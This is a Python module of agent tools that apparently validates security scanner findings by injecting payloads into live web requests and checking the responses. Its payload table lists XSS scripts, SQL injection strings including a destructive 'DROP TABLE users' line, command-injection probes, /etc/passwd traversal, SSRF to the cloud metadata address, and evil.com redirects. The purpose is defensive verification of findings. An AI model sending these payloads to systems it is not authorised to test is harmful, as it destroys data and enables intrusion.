"""
Vulnerability Validator Tools - For validating security findings against live applications.
"""
import re
import json
import uuid
from urllib.parse import urlparse, parse_qsl
import requests
from smolagents import tool
from . import config


VALIDATION_PAYLOADS = {
    "XSS": [
        '<script>alert("VALIDATOR-{uuid}")</script>',
        '<img src=x onerror=alert("VALIDATOR-{uuid}")>',
        '"><script>alert("VALIDATOR-{uuid}")</script>',
        "'-alert('VALIDATOR-{uuid}')-'",
    ],
    "Stored XSS": [
        '<script>alert("VALIDATOR-{uuid}")</script>',
        '<img src=x onerror=alert("VALIDATOR-{uuid}")>',
        '<svg onload=alert("VALIDATOR-{uuid}")>',
    ],
    "Reflected XSS": [
        '<script>alert("VALIDATOR-{uuid}")</script>',
        '"><img src=x onerror=alert("VALIDATOR-{uuid}")>',
    ],
    "SQL Injection": [
        "' OR '1'='1",
        "1' OR '1'='1' --",
        "1; DROP TABLE users--",
        "' UNION SELECT NULL--",
        "1' AND SLEEP(5)--",
    ],
    "SQLi": [
        "' OR '1'='1",
        "1' OR '1'='1' --",
        "' UNION SELECT NULL--",
    ],
    "Command Injection": [
        "; echo VALIDATOR-{uuid}",
        "| echo VALIDATOR-{uuid}",
        "$(echo VALIDATOR-{uuid})",
        "`echo VALIDATOR-{uuid}`",
    ],
    "Path Traversal": [
        "../../../etc/passwd",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    ],
    "SSRF": [
        "http://127.0.0.1:80",
        "http://localhost:80",
        "http://169.254.169.254/latest/meta-data/",
    ],
    "Open Redirect": [
        "//evil.com",
        "https://evil.com",
        "/\\evil.com",
    ],
}

VERIFICATION_PATTERNS = {
    "XSS": [
        r'<script>alert\("VALIDATOR-[^"]+"\)</script>',
        r'onerror=alert\("VALIDATOR-[^"]+"\)',
        r'onload=alert\("VALIDATOR-[^"]+"\)',
    ],
    "Stored XSS": [
        r'<script>alert\("VALIDATOR-[^"]+"\)</script>',
        r'onerror=alert\("VALIDATOR-[^"]+"\)',
        r'onload=alert\("VALIDATOR-[^"]+"\)',
    ],
    "Reflected XSS": [
        r'<script>alert\("VALIDATOR-[^"]+"\)</script>',
        r'onerror=alert\("VALIDATOR-[^"]+"\)',
    ],
    "SQL Injection": [
        r"error.*sql",
        r"mysql.*error",
        r"syntax.*error",
        r"ORA-\d{5}",
        r"PostgreSQL.*ERROR",
        r"sqlite.*error",
    ],
    "SQLi": [
        r"error.*sql",
        r"syntax.*error",
    ],
    "Command Injection": [
        r"VALIDATOR-[a-f0-9-]+",
        r"root:.*:0:0:",
    ],
    "Path Traversal": [
        r"root:.*:0:0:",
        r"\[boot loader\]",
    ],
}


@tool
def parse_raw_http_request(raw_request: str) -> dict:
    """
    Parse a raw HTTP request string into structured components.

    Args:
        raw_request (str): Raw HTTP request string from CSV Comment field.

    Returns:
        dict: Parsed request with method, url, headers, body, etc.
    """
    lines = raw_request.strip().split('\n')
    if not lines:
        return {"error": "Empty request"}

    request_line_match = re.match(
        r'^(GET|POST|PUT|DELETE|PATCH|OPTIONS|HEAD)\s+([^\s]+)\s+HTTP/[\d.]+',
        lines[0].strip(),
        re.IGNORECASE
    )

    if not request_line_match:
        return {"error": f"Invalid request line: {lines[0]}"}

    method = request_line_match.group(1).upper()
    path = request_line_match.group(2)

    headers = {}
    body = ""
    body_started = False

    for i, line in enumerate(lines[1:], start=1):
        line = line.strip()
        if not line and not body_started:
            body_started = True
            continue

        if body_started:
            body += line + "\n"
        elif ':' in line:
            key, value = line.split(':', 1)
            headers[key.strip()] = value.strip()

    body = body.strip()

    host = headers.get('Host', headers.get('host', ''))
    scheme = 'https' if '443' in host else 'http'
    full_url = f"{scheme}://{host}{path}"

    content_type = headers.get('Content-Type', headers.get('content-type', ''))

    parsed_body = None
    if body:
        if 'application/json' in content_type:
            try:
                parsed_body = json.loads(body)
            except json.JSONDecodeError:
                parsed_body = body
        else:
            parsed_body = dict(parse_qsl(body)) if '=' in body else body

    return {
        "method": method,
        "url": full_url,
        "path": path,
        "host": host,
        "headers": headers,
        "body": body,
        "parsed_body": parsed_body,
        "content_type": content_type,
    }


@tool
def get_validation_payloads(vulnerability_type: str) -> dict:
    """
    Get validation payloads for a specific vulnerability type.

    Args:
        vulnerability_type (str): Type of vulnerability (e.g., "Stored XSS", "SQL Injection").

    Returns:
        dict: Payloads list and unique marker UUID for verification.
    """
    marker_uuid = str(uuid.uuid4())[:8]

    vuln_key = None
    vuln_lower = vulnerability_type.lower()
    for key in VALIDATION_PAYLOADS:
        if key.lower() in vuln_lower or vuln_lower in key.lower():
            vuln_key = key
            break

    if not vuln_key:
        for key in VALIDATION_PAYLOADS:
            if any(word in vuln_lower for word in key.lower().split()):
                vuln_key = key
                break

    if not vuln_key:
        return {
            "error": f"No payloads defined for vulnerability type: {vulnerability_type}",
            "available_types": list(VALIDATION_PAYLOADS.keys()),
        }

    payloads = [p.format(uuid=marker_uuid) for p in VALIDATION_PAYLOADS[vuln_key]]

    return {
        "vulnerability_type": vuln_key,
        "marker_uuid": marker_uuid,
        "payloads": payloads,
    }


@tool
def send_validation_request(
    method: str,
    url: str,
    headers: dict,
    body: str = None,
    timeout: int = 10
) -> dict:
    """
    Send an HTTP request to the target application for validation.

    Args:
        method (str): HTTP method (GET, POST, PUT, etc.).
        url (str): Full URL to send request to.
        headers (dict): HTTP headers dictionary.
        body (str): Request body (JSON string or form data).
        timeout (int): Request timeout in seconds.

    Returns:
        dict: Response status, headers, body, and timing info.
    """
    headers_to_send = {k: v for k, v in headers.items()
                       if k.lower() not in ['host', 'content-length', 'connection']}

    try:
        response = requests.request(
            method=method,
            url=url,
            headers=headers_to_send,
            data=body,
            timeout=timeout,
            verify=False,
            allow_redirects=False
        )

        return {
            "success": True,
            "status_code": response.status_code,
            "headers": dict(response.headers),
            "body": response.text[:5000],
            "elapsed_ms": response.elapsed.total_seconds() * 1000,
            "url": str(response.url),
        }
    except requests.exceptions.Timeout:
        return {"success": False, "error": "Request timed out"}
    except requests.exceptions.ConnectionError as e:
        return {"success": False, "error": f"Connection error: {str(e)}"}
    except Exception as e:
        return {"success": False, "error": f"Request failed: {str(e)}"}


@tool
def inject_payload_into_body(body: str, parameter: str, payload: str, content_type: str) -> str:
    """
    Inject a validation payload into a specific parameter of the request body.

    Args:
        body (str): Original request body.
        parameter (str): Parameter name to inject into (e.g., "message").
        payload (str): Payload to inject.
        content_type (str): Content-Type of the body.

    Returns:
        str: Modified body with payload injected.
    """
    if 'application/json' in content_type:
        try:
            data = json.loads(body)
            if parameter in data:
                data[parameter] = payload
            else:
                for key in data:
                    if parameter.lower() in key.lower():
                        data[key] = payload
                        break
                else:
                    data[parameter] = payload
            return json.dumps(data)
        except json.JSONDecodeError:
            return body.replace(f'"{parameter}":', f'"{parameter}":"{payload}"')
    else:
        parts = dict(parse_qsl(body))
        if parameter in parts:
            parts[parameter] = payload
        else:
            parts[parameter] = payload
        return '&'.join(f"{k}={v}" for k, v in parts.items())


@tool
def verify_exploitation(
    vulnerability_type: str,
    response_body: str,
    marker_uuid: str,
    original_payload: str
) -> dict:
    """
    Verify if the exploitation was successful by checking the response.

    Args:
        vulnerability_type (str): Type of vulnerability being tested.
        response_body (str): Response body from the validation request.
        marker_uuid (str): Unique marker UUID used in the payload.
        original_payload (str): The payload that was sent.

    Returns:
        dict: Verification result with TP/FP determination and evidence.
    """
    vuln_key = None
    vuln_lower = vulnerability_type.lower()
    for key in VERIFICATION_PATTERNS:
        if key.lower() in vuln_lower or vuln_lower in key.lower():
            vuln_key = key
            break

    if marker_uuid and marker_uuid in response_body:
        payload_pattern = re.escape(original_payload).replace(r'\{uuid\}', marker_uuid)
        if re.search(payload_pattern, response_body):
            return {
                "result": "TRUE_POSITIVE",
                "confidence": "HIGH",
                "evidence": f"Payload with marker '{marker_uuid}' found unescaped in response",
                "matched_pattern": "exact_payload_match",
            }

    if vuln_key and vuln_key in VERIFICATION_PATTERNS:
        for pattern in VERIFICATION_PATTERNS[vuln_key]:
            match = re.search(pattern, response_body, re.IGNORECASE)
            if match:
                return {
                    "result": "TRUE_POSITIVE",
                    "confidence": "MEDIUM",
                    "evidence": f"Pattern matched: {match.group(0)}",
                    "matched_pattern": pattern,
                }

    if 'xss' in vuln_lower:
        xss_indicators = ['<script', 'onerror=', 'onload=', 'javascript:', '<svg', '<img']
        for indicator in xss_indicators:
            if indicator in response_body.lower() and indicator in original_payload.lower():
                return {
                    "result": "TRUE_POSITIVE",
                    "confidence": "MEDIUM",
                    "evidence": f"XSS indicator '{indicator}' found in response",
                    "matched_pattern": "xss_indicator",
                }

    return {
        "result": "FALSE_POSITIVE",
        "confidence": "MEDIUM",
        "evidence": "Payload not found in response or was properly escaped/sanitized",
        "matched_pattern": None,
    }


@tool
def validate_stored_xss(
    parsed_request: dict,
    payload: str,
    marker_uuid: str,
    parameter: str,
    retrieval_endpoint: str = None
) -> dict:
    """
    Validate a Stored XSS finding by sending payload and retrieving stored data.

    Args:
        parsed_request (dict): Parsed HTTP request from parse_raw_http_request.
        payload (str): XSS payload to inject.
        marker_uuid (str): Unique marker for verification.
        parameter (str): Parameter to inject payload into.
        retrieval_endpoint (str): Endpoint to GET stored data (optional, will guess if not provided).

    Returns:
        dict: Complete validation result with TP/FP determination.
    """
    modified_body = inject_payload_into_body(
        parsed_request['body'],
        parameter,
        payload,
        parsed_request['content_type']
    )

    store_response = send_validation_request(
        method=parsed_request['method'],
        url=parsed_request['url'],
        headers=parsed_request['headers'],
        body=modified_body,
    )

    if not store_response.get('success'):
        return {
            "validation_result": "ERROR",
            "error": f"Failed to send store request: {store_response.get('error')}",
            "store_response": store_response,
        }

    if retrieval_endpoint:
        scheme = 'https' if '443' in parsed_request['host'] else 'http'
        retrieve_url = f"{scheme}://{parsed_request['host']}{retrieval_endpoint}"
    else:
        retrieve_url = parsed_request['url'].replace(parsed_request['path'].split('?')[0],
                                                      parsed_request['path'].split('?')[0])

    retrieve_response = send_validation_request(
        method='GET',
        url=retrieve_url,
        headers={k: v for k, v in parsed_request['headers'].items()
                if k.lower() not in ['content-type', 'content-length']},
    )

    if not retrieve_response.get('success'):
        return {
            "validation_result": "INCONCLUSIVE",
            "reason": "Could not retrieve stored data to verify XSS",
            "store_response": store_response,
            "retrieve_response": retrieve_response,
        }

    verification = verify_exploitation(
        vulnerability_type="Stored XSS",
        response_body=retrieve_response['body'],
        marker_uuid=marker_uuid,
        original_payload=payload,
    )

    return {
        "validation_result": verification['result'],
        "confidence": verification['confidence'],
        "evidence": verification['evidence'],
        "store_response_status": store_response['status_code'],
        "retrieve_response_status": retrieve_response['status_code'],
        "payload_used": payload,
        "parameter": parameter,
    }
